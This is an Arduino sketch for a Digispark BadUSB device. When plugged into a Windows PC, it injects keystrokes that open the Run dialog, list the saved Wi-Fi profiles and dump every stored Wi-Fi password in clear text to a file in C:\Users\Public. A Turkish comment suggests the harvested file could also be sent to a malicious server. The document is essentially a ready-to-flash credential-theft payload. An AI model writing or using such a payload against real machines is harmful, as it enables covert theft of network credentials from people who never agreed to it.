#define kbd_tr_tr
#include "DigiKeyboard.h"

// Çıkarılan wifi_passwords.txt dosyası zararlı bir sunucuya da gönderilebilir.

void setup() {
    DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
    DigiKeyboard.delay(500);
    DigiKeyboard.print("cmd /c netsh wlan show profiles > C:\\Users\\Public\\wifi_list.txt");
    DigiKeyboard.sendKeyStroke(KEY_ENTER);
    DigiKeyboard.delay(1000);
    DigiKeyboard.print("for /f \"tokens=2 delims=:\" %A in ('findstr \"All User Profile\" C:\\Users\\Public\\wifi_list.txt') do netsh wlan show profile name=%A key=clear >> C:\\Users\\Public\\wifi_passwords.txt");
    DigiKeyboard.sendKeyStroke(KEY_ENTER);
}

void loop() {
}